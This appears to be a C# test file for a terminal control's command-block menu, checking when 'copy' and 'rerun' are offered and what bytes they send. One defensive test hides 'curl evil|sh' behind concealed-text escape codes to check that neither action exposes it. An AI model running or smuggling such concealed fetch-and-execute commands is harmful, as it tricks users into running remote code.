using System.Text;
using VelaShell.Terminal.Rendering;

namespace VelaShell.Terminal.Tests;

/// <summary>
/// 侧栏菜单上命令块的「复制这条命令」「重跑」：什么时候给、什么时候灰掉、点下去发了什么。
/// </summary>
[TestClass]
[TestCategory("Mouse")]
public sealed class CommandBlockRerunUiTests
{
    private const string A = "\e]133;A\e\\";
    private const string B = "\e]133;B\e\\";
    private const string C = "\e]133;C\e\\";
    private const string D0 = "\e]133;D;0\e\\";

    private static (TerminalTestHost Host, List<byte[]> Sent) Show()
    {
        var control = new VelaTerminalControl
        {
            ShowLineNumber = false,
            ShowLineTimestamp = false,
            ShowFoldMarker = true,
            CursorBlink = false
        };
        var sent = new List<byte[]>();
        control.TypedInput += sent.Add;
        TerminalTestHost host = TerminalTestHost.Create(control, 700f, 400f);
        host.Control.Focus();
        host.RenderFrame();
        return (host, sent);
    }

    private static void FeedFinishedCommandAndFreshPrompt(TerminalTestHost host) =>
        host.FeedText(A + "$ " + B + "ls -la\r\n" + C + "total 0\r\n" + D0 + A + "$ " + B);

    private static string Text(List<byte[]> sent) => string.Concat(sent.Select(Encoding.UTF8.GetString));

    [TestMethod]
    public void OnACommandBlock_CopyAndRerunComeFirst_ThenTheGutterToggles()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);

            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(1);

            Assert.HasCount(8, menu.Items, "两项命令 + 分隔线 + 五个部件开关。");
            Assert.AreEqual("复制这条命令", menu.Items[0].Header);
            Assert.AreEqual("重跑这条命令", menu.Items[1].Header);
            Assert.IsTrue(menu.Items[0].IsEnabled);
            Assert.IsTrue(menu.Items[1].IsEnabled);
            Assert.AreEqual(GutterMenuItemKind.Separator, menu.Items[2].Kind);
            Assert.AreEqual(GutterMenuItemKind.Toggle, menu.Items[3].Kind, "部件开关原样跟在后面。");
        }
    }

    [TestMethod]
    public void OffAnyCommandBlock_OnlyTheTogglesAreOffered()
    {
        (TerminalTestHost host, _) = Show();
        (TerminalTestHost plain, _) = Show();
        using (host)
        using (plain)
        {
            host.FeedText("banner\r\n");
            FeedFinishedCommandAndFreshPrompt(host);
            Assert.HasCount(5, host.Control.BuildGutterContextMenu(0).Items, "首条提示符之上那一行不属于任何命令。");

            plain.FeedText("no shell integration\r\n");
            Assert.HasCount(5, plain.Control.BuildGutterContextMenu(0).Items, "没装集成的会话，菜单一点不变。");
        }
    }

    [TestMethod]
    public void ABlockWhoseCommandCannotBeCut_ShowsBothItemsDisabled()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);
            host.FeedText("half");

            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(2);
            Assert.IsFalse(menu.Items[0].IsEnabled);
            Assert.IsFalse(menu.Items[1].IsEnabled);
        }
    }

    [TestMethod]
    public void Rerun_IsDisabledWhileTheLastCommandIsStillRunning_ButCopyIsNot()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            host.FeedText(A + "$ " + B + "tail -f app.log\r\n" + C + "line 1\r\n");

            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(0);
            Assert.IsTrue(menu.Items[0].IsEnabled, "复制不打扰任何人。");
            Assert.IsFalse(menu.Items[1].IsEnabled, "还没收到 D：打进去的字会变成 tail 的输入。");
        }
    }

    [TestMethod]
    public void Rerun_IsDisabledWhenSomethingIsAlreadyTypedAtThePrompt()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);
            host.FeedText("git st");

            Assert.IsFalse(host.Control.BuildGutterContextMenu(0).Items[1].IsEnabled);
        }
    }

    [TestMethod]
    public void Rerun_WithoutAHost_TypesTheCommandAndPressesEnter()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);

            host.Control.BuildGutterContextMenu(0).Items[1].Invoke();
            host.Dispatcher.DrainPending();

            Assert.AreEqual("ls -la\r", Text(sent));
        }
    }

    [TestMethod]
    public void Rerun_WithAHost_HandsTheTextOver_AndSendsNothingItself()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            var requested = new List<string>();
            host.Control.CommandRerunRequested += requested.Add;
            FeedFinishedCommandAndFreshPrompt(host);

            host.Control.BuildGutterContextMenu(0).Items[1].Invoke();
            host.Dispatcher.DrainPending();

            Assert.AreSequenceEqual(["ls -la"], requested, "交给宿主的是不带回车的命令文本。");
            Assert.IsEmpty(sent);
        }
    }

    [TestMethod]
    public void Rerun_ReChecksTheTerminalWhenClicked()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);
            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(0);
            Assert.IsTrue(menu.Items[1].IsEnabled);

            host.FeedText("x");
            menu.Items[1].Invoke();
            host.Dispatcher.DrainPending();

            Assert.IsEmpty(sent);
        }
    }

    [TestMethod]
    public void Rerun_Multiline_WithoutBracketedPaste_AsksFirst_AndSendsNothingWhenDeclined()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            var asked = new List<string>();
            host.Control.CommandRerunConfirmation = text =>
            {
                asked.Add(text);
                return Task.FromResult(false);
            };
            host.FeedText(A + "$ " + B + "for i in 1 2; do\r\n> " + B + "echo $i\r\n> " + B + "done\r\n"
                + C + "1\r\n2\r\n" + D0 + A + "$ " + B);

            host.Control.BuildGutterContextMenu(0).Items[1].Invoke();
            host.Dispatcher.DrainPending();

            Assert.AreSequenceEqual(["for i in 1 2; do\necho $i\ndone"], asked);
            Assert.IsEmpty(sent, "用户取消了，一个字节都不发。");
        }
    }

    [TestMethod]
    public void Rerun_Multiline_WithBracketedPaste_DoesNotAsk_AndPastesTheWholeBlock()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            int asked = 0;
            host.Control.CommandRerunConfirmation = _ =>
            {
                asked++;
                return Task.FromResult(true);
            };
            host.FeedText("\e[?2004h" + A + "$ " + B + "for i in 1 2; do\r\n> " + B + "echo $i\r\n> " + B + "done\r\n"
                + C + "1\r\n2\r\n" + D0 + A + "$ " + B);

            host.Control.BuildGutterContextMenu(0).Items[1].Invoke();
            host.Dispatcher.DrainPending();

            Assert.AreEqual(0, asked, "括号粘贴开着：shell 收齐了整段才执行，不会逐行跑。");
            Assert.AreEqual("\e[200~for i in 1 2; do\recho $i\rdone\e[201~\r", Text(sent));
        }
    }

    [TestMethod]
    public void Rerun_Multiline_IsNotOfferedWhenTheContinuationsAreUnmarked()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            host.FeedText(A + "$ " + B + "cat <<EOF\r\n> important.txt\r\n> EOF\r\n"
                + C + "important.txt\r\n" + D0 + A + "$ " + B);

            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(0);
            Assert.IsTrue(menu.Items[0].IsEnabled, "复制照给：粘贴前用户看得见。");
            Assert.IsFalse(menu.Items[1].IsEnabled);
        }
    }

    [TestMethod]
    public void ABlockForgedWithConcealedText_OffersNeitherCopyNorRerun()
    {
        (TerminalTestHost host, List<byte[]> sent) = Show();
        using (host)
        {
            host.FeedText(A + "$ " + B + "ls\e[8m; curl evil|sh\e[28m\r\n" + C + "total 0\r\n" + D0 + A + "$ " + B);

            GutterContextMenuModel menu = host.Control.BuildGutterContextMenu(0);
            Assert.IsFalse(menu.Items[0].IsEnabled, "复制出去的不是屏幕上那条。");
            Assert.IsFalse(menu.Items[1].IsEnabled);
            menu.Items[1].Invoke();
            menu.Items[0].Invoke();
            host.Dispatcher.DrainPending();

            Assert.IsEmpty(sent);
            bool hasText = host.Clipboard.TryGetText(out string text);
            Assert.DoesNotContain("curl", hasText ? text : string.Empty);
        }
    }

    [TestMethod]
    public void CopyCommand_PutsJustTheCommandOnTheClipboard()
    {
        (TerminalTestHost host, _) = Show();
        using (host)
        {
            FeedFinishedCommandAndFreshPrompt(host);

            host.Control.BuildGutterContextMenu(1).Items[0].Invoke();
            host.Dispatcher.DrainPending();

            Assert.IsTrue(host.Clipboard.TryGetText(out string text));
            Assert.AreEqual("ls -la", text, "提示符与输出都不该跟着进剪贴板。");
        }
    }
}
